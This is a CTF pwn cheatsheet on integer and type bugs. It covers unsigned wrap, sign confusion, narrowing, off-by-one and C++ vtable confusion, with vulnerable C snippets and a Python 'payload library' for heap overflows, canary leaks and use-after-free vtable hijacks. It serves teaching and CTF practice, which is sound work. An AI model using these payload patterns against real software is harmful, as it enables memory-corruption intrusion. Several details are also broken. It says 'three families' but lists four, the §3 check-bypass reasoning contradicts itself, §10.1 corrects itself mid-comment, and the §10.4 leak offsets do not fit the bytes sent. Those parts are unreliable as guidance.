# Integer / Type Bugs — CTF Pwn Cheatsheet

> Integer overflow, underflow, sign confusion, off-by-one, type confusion. The unglamorous bug class that hides behind innocent-looking code. CTF reality: integer bugs themselves rarely give RCE — they're the *primitive enabler* for a stack/heap overflow, allocation mistake, or auth bypass.
> **Beginner path**: §0–§3 for theory + classic patterns. §4–§5 for chains. §6 for type confusion (C++).

---

## 0. Mental model

Three families:

1. **Arithmetic overflow** — value wraps around (`uint32 max + 1 = 0`).
2. **Sign confusion** — comparing signed to unsigned causes weird truth values.
3. **Off-by-one** — loop boundary error → write or read 1 byte too many.
4. **Type confusion** — treat object as wrong type (C++ vtable mismatch).

Each can yield:
- **Heap-side**: too-small allocation → buffer overflow.
- **Stack-side**: too-large copy → stack BoF.
- **Auth side**: bypass length / size checks → access forbidden data.

### Signals

- Code uses `size_t`, `int`, `unsigned int`, `short`, `char` for sizes — mixing them invites bugs.
- `if (size < MAX) malloc(size + N)` where `size + N` can overflow.
- `if (x < y)` where x is signed and y is unsigned.
- Loops with `<` vs `<=`.
- C++ casts (`static_cast`, `reinterpret_cast`, no `dynamic_cast`).
- `memcpy(dst, src, user_n)` where `user_n` is signed.

---

## 1. Integer overflow primer

### 1.1 Unsigned wrap

```c
uint32_t x = 0xFFFFFFFF;
x += 1;           // x = 0
```

```c
size_t size = user_input;
size += 8;        // if user_input = 0xFFFFFFFF...F8, wraps to 0
buf = malloc(size);   // malloc(0) = ~24 bytes
read(0, buf, user_input);   // copies WAY more than allocated → heap overflow
```

The classic **"allocation size manipulation"** pattern.

### 1.2 Signed wrap (undefined behavior in C, but works in practice)

```c
int32_t x = 0x7FFFFFFF;
x += 1;           // x = -2147483648 (INT_MIN)
```

```c
int n = user_input;
if (n > BUF_SIZE) error();   // n > 1024 → reject; but n = -1 → -1 > 1024 is FALSE → OK
memcpy(dst, src, n);          // memcpy reads n as size_t → 0xFFFFFFFF...F → huge copy → crash/RCE
```

`-1` cast to `size_t` becomes `SIZE_MAX` → massive copy.

### 1.3 Narrowing conversion

```c
char count = user_input;        // user gives 256, count = 0 (truncated to 8 bits)
for (int i = 0; i < count; i++) { ... }   // loops 0 times
```

Or worse:
```c
short n = user_input;            // user gives 65536, n = 0
buf = malloc(n);                 // 0 alloc
copy_data(buf, src, user_input); // huge copy
```

### 1.4 Multiplication overflow

```c
size_t total = num_elements * sizeof(thing);
// If num_elements * sizeof(thing) overflows → smaller alloc than expected
buf = malloc(total);
for (int i = 0; i < num_elements; i++) buf[i] = ...;   // OOB write
```

Famous: **PHP `imagecreatetruecolor`** had this bug.

---

## 2. Detection — patterns to look for

In source/decompile, hunt:

```c
// Pattern A: addition overflow
malloc(size + offset)
malloc(size + sizeof(header))
malloc(count * sizeof(elem))

// Pattern B: signed comparison
int n = user_input;
if (n > MAX) bad();
copy(.., n);

// Pattern C: narrowing
unsigned short count;
count = user_input;

// Pattern D: off-by-one
for (i = 0; i <= N; i++) buf[i] = ...;     // <= instead of <
strncpy(buf, src, sizeof(buf));             // doesn't null-terminate

// Pattern E: subtraction underflow
size_t remaining = total - used;            // if used > total, wraps
```

---

## 3. Classic exploit chain — integer overflow → heap BoF

```c
// Vulnerable code
struct note { int size; char *content; };
struct note *new_note(int size) {
    struct note *n = malloc(sizeof(*n));
    if (size < 0) return NULL;            // signed check
    if (size > 0x1000) return NULL;       // size check
    n->size = size;
    n->content = malloc(size + 8);        // +8 for header — OVERFLOW HERE
    return n;
}
void write_note(struct note *n, char *data) {
    memcpy(n->content, data, n->size);    // attacker writes size bytes
}
```

If `size = 0xFFFFFFF8` (passes "< 0" check since unsigned, passes "> 0x1000" check if signed compared) → `size + 8 = 0` → `malloc(0)` returns tiny chunk → `memcpy` writes 4GB. Crash or heap massacre.

Smarter: `size = 0x7FFFFFFF - 7` → `size + 8 = 0x80000000` which overflows to negative? Depends on type. Aim for small alloc + huge copy.

### Exploit step-by-step

```python
# 1. Allocate small chunks before to control layout.
add(0, 0x40, b'A')
add(1, 0x40, b'B')

# 2. Trigger overflow:
add(2, 0xFFFFFFF8, b'AAA')                       # size + 8 = 0; malloc(0)

# 3. Write to "small" chunk → spills into adjacent → corrupt metadata.
edit(2, b'A' * 0x100 + p64(0x71) + ... )

# 4. Continue heap exploit chain.
```

---

## 4. Sign confusion exploit

```c
char buf[100];
void copy(int n) {
    if (n > sizeof(buf)) return;     // n is int; sizeof is size_t (unsigned)
    memcpy(buf, src, n);              // n auto-promotes
}
```

`n = -1`. `-1 > 100` (where 100 is unsigned 100): in C, signed-unsigned comparison promotes signed to unsigned. `-1` becomes `0xFFFFFFFF`. `0xFFFFFFFF > 100` = true. Check rejects.

But what about:

```c
short n = user_input;       // narrow to short
if (n > 100) return;
memcpy(buf, src, n);
```

Cast user input (int) to short. User gives 0x10000 → short = 0. 0 > 100 = false. memcpy with size 0. Safe.

User gives 0x10001 → short = 1. Safe.
User gives 0xFFFF8000 → short = -32768. `-32768 > 100` (signed compare) = false. memcpy promotes to size_t = 0xFFFFFFFFFFFF8000 → huge.

Sign confusion bug → BoF.

---

## 5. Off-by-one — the workhorse

### 5.1 Stack off-by-one

```c
char buf[64];
read(0, buf, 64);             // exactly 64 bytes, no NULL terminator
buf[64] = 0;                   // OOB write!
```

That extra byte may:
- Clobber lowest byte of saved RBP / canary.
- Trip canary check.
- If canary's first byte was `\x00`, overwriting with anything reveals the canary (because puts now prints further).

### 5.2 Heap off-by-one (poison null byte)

Most common form. Already covered in heap-glibc.md §10. The off-by-one corrupts the next chunk's `size` field — usually the low byte to `\x00` (clears `PREV_INUSE`).

### 5.3 Loop boundary

```c
for (int i = 0; i <= 10; i++) buf[i] = data[i];   // writes 11 bytes
```

vs:

```c
for (int i = 0; i < 10; i++) ...;                  // 10 bytes
```

Tiny but ubiquitous.

### 5.4 strncpy / snprintf weirdness

```c
char buf[10];
strncpy(buf, src, sizeof(buf));    // 10 bytes copied; no NULL if src >= 10 chars
puts(buf);                          // reads past buf until NULL → leak
```

`strncpy` doesn't NULL-terminate when source is at least N. Subsequent string ops read garbage.

```c
snprintf(buf, n, "%s", src);       // writes at most n-1 chars + NULL → SAFE
```

But:
```c
snprintf(buf, n, src);              // FORMAT STRING VULN!
```

---

## 6. Type confusion (C++)

### 6.1 The bug

```cpp
class Base { virtual void foo() { ... } };
class Derived : public Base { int extra; virtual void foo() override { ... } };

Base *b = new Derived();
b->foo();                        // virtual dispatch → calls Derived::foo
```

If you can mutate the vtable pointer (offset 0 of object), or convince C++ that a `Base` is a `Derived` and access `Derived::extra` — type confusion.

### 6.2 Vtable hijack via UAF

```cpp
Base *p = new Derived();
delete p;
p = new SomeOtherType();    // SAME memory, different vtable
attacker_input();           // overwrite vtable pointer via UAF
p->foo();                    // calls attacker-controlled function
```

The classic C++ UAF chain.

### 6.3 Specific CTF patterns

```cpp
// Pattern: container holding different types
std::vector<Base*> objects;
// User can append Base* or Derived*. User says "this is type X" via int field.
// If lookup uses index from user → user picks "type 2 = MyClass" but actual obj is "type 1 = OtherClass".
// Vtable mismatch → arbitrary call.
```

### 6.4 Mitigations

CFI (Control Flow Integrity), CHERI, VTGuard — block arbitrary indirect calls. Bypass: find allowed targets.

---

## 7. Integer overflow + format string

```c
char buf[100];
int n = snprintf(buf, sizeof(buf), "%d", user_input);
if (n > sizeof(buf)) error();
// n is the would-have-written count, NOT actual count.
// If snprintf truncated, n can be >> sizeof(buf), but if n is signed, may be -1 on error.
```

Famous: `snprintf` returns -1 on encoding error → if treated as unsigned size, becomes huge → subsequent ops fail strangely.

---

## 8. Recent CTF integer-bug archetypes

| Pattern | Setup | Win |
|---|---|---|
| **Heap chunk size = user_input * sizeof(T)** | unchecked multiply | allocator overflow, BoF |
| **malloc(size + 8) with size near SIZE_MAX** | unsigned wrap | tiny alloc, BoF |
| **Signed length comparison + unsigned memcpy** | sign confusion | massive copy |
| **`short` truncation of `int` length** | narrowing | wrong size |
| **Off-by-null on heap chunk** | classic | House of Einherjar |
| **`for (i = 0; i <= n; i++)` loop** | off-by-one read/write | stack BoF |
| **C++ UAF + vtable spray** | type confusion | RCE via virtual call |
| **C++ container index OOB** | unchecked index | arbitrary leak |
| **`int realloc_size = ...` for negative** | signed | wrong-size buffer |
| **Stack alignment off-by-one** | corrupt canary first byte | leak canary via puts |
| **`strncpy` without explicit null** | leak | read past intended end |
| **Loop counter on freed object** | UAF + count manipulation | wrong-count free / use |

---

## 9. Decision tree

```
Source code accessible?
├─ YES → grep for:
│   - malloc(size [* +] OFFSET)
│   - int / short / char sizes
│   - <= in for loops
│   - signed vs unsigned compares
│   - strncpy / snprintf without explicit null
│
└─ NO  → fuzz with extreme values:
        - 0, 1, -1 (0xFFFFFFFF)
        - INT_MAX, INT_MIN
        - 0x7FFFFFFF, 0x80000000
        - 0xFFFFFFFF, 0xFFFFFFF0
        - SIZE_MAX
        - Very small (1), very large (millions)

Crash detected?
├─ Wraps to tiny size → heap exploit chain
├─ Reads/writes wildly → stack/heap BoF
├─ Off-by-one observed → poison null byte / canary leak
└─ Sign-confused condition → bypass check
```

---

## 10. Payload library

### 10.1 Allocation-overflow trigger

```python
# malloc(size + 8) where size + 8 must overflow
# Want final malloc to return small chunk (e.g., 0x20)
# size + 8 = 0x20 → size = 0x18 (no overflow needed; just small alloc)
# size + 8 = 0  → size = 0xfffffffffffffff8 → wraps; malloc(0)
# size + 8 = 0x10 → size = 0xfffffffffffffff8 - WAIT, that's 0
# Actually: malloc(size+8) where you control size:
#   For overflow: size = 2^32 - 8 (uint32) → size + 8 = 0
#   But malloc takes size_t (64-bit); only useful if intermediate var is uint32

# Common payload:
size = 0xFFFFFFFF                    # uint32 max; if +8 happens in uint32, → 7
trigger_alloc(size)
# Now allocated chunk has only 8 bytes, but user-controlled "size" lets writes of 0xFFFFFFFF bytes
```

### 10.2 Sign-confusion bypass

```python
# Bypass length check
size = -1                            # 0xFFFFFFFFFFFFFFFF when cast to size_t
trigger_copy(size)
# memcpy with size_t = SIZE_MAX → crash on most pages, but may copy a huge chunk first
```

### 10.3 Narrowing

```python
# Make short = 0
size = 0x10000                       # truncated to 16-bit = 0
malloc_alloc(size)
```

### 10.4 Off-by-one stack canary leak

```python
# Send exactly 65 bytes when buf is 64 — overwrites canary's NULL byte
io.send(b'A' * 65)
# Now puts(buf) reads past canary first byte → leaks canary's remaining 7 bytes
io.recv(60)                          # skip our A's
leak = io.recv(7)
canary = u64(b'\x00' + leak)
```

### 10.5 C++ UAF type confusion

```python
# Pseudo: create Base, delete, create Derived (same memory), interact as Base
add(0, type=1, payload=b'A')         # creates SomeClass (size 0x20)
delete(0)                             # freed
add(1, type=2, payload=p64(fake_vtable))  # malloc reuses chunk; payload is the vtable ptr
invoke(0)                             # uses freed pointer; reads fake vtable
```

### 10.6 Loop off-by-one

```python
# If loop is "for (i = 0; i <= n; i++) buf[i] = data[i];"
# Sending n bytes overruns by 1.
# If buf is at known offset to canary/RIP, target precisely.
```

---

## 11. Common gotchas

- **In C, integer overflow on signed is undefined behavior**, but compilers usually wrap.
- **size_t is unsigned** — `size_t(-1)` = `SIZE_MAX`.
- **`sizeof(buf)`** returns array size for stack arrays, but returns `sizeof(ptr)` (= 8) for heap pointers. Common bug.
- **`strncpy` doesn't always NULL-terminate.** Subsequent string ops read OOB.
- **`snprintf` returns the WOULD-HAVE-WRITTEN count**, not actual. Beware truncation logic.
- **`int n = strtol(...)`** — if user gives non-numeric, returns 0 → bypass.
- **`fgets(buf, n, stdin)`** reads up to n-1 chars + null. The "-1" is the off-by-one footgun.
- **`read(fd, buf, n)`** reads up to n bytes, NO null. If you assume it null-terminates, you have a bug.
- **C++ `delete` doesn't NULL the pointer.** UAF setup.
- **C++ `delete[]` vs `delete`** — wrong one causes corruption.
- **C++ exception thrown during constructor** — partially constructed object may be UAF source.
- **Integer overflow in multiplication is HARDER to catch** — `a * b` where both look reasonable but product wraps.
- **For 32-bit binaries**: many int sizes are 4 bytes; overflow at 0xFFFFFFFF.
- **For 64-bit binaries**: int is still 4 bytes (LP64). size_t is 8. Mixing them = bug.

---

## 12. Sources

- **CWE-190** (Integer Overflow) — for the formal taxonomy.
- **CWE-191** (Integer Underflow).
- **CWE-194** (Signed → Unsigned conversion).
- **CWE-787** (OOB write).
- **CTF101 — Binary Exploitation: Integer Bugs**.
- **HackTricks /binary-exploitation/heap/heap-overflow#integer-overflow**.
- **"Smashing the Integer for Fun and Profit"** — Phrack article.
- **Microsoft's "Integer security in C"**.
- **modern OSS bug bounty disclosures** — Chrome, Linux kernel — many integer bugs.

---

**Print this. Integer bugs are RARELY the final RCE — they're the *enabler*. Hunt for: too-small alloc, too-big copy, sign-flipped check, off-by-one loop boundary. Chain with stack/heap technique from the other cheatsheets.**
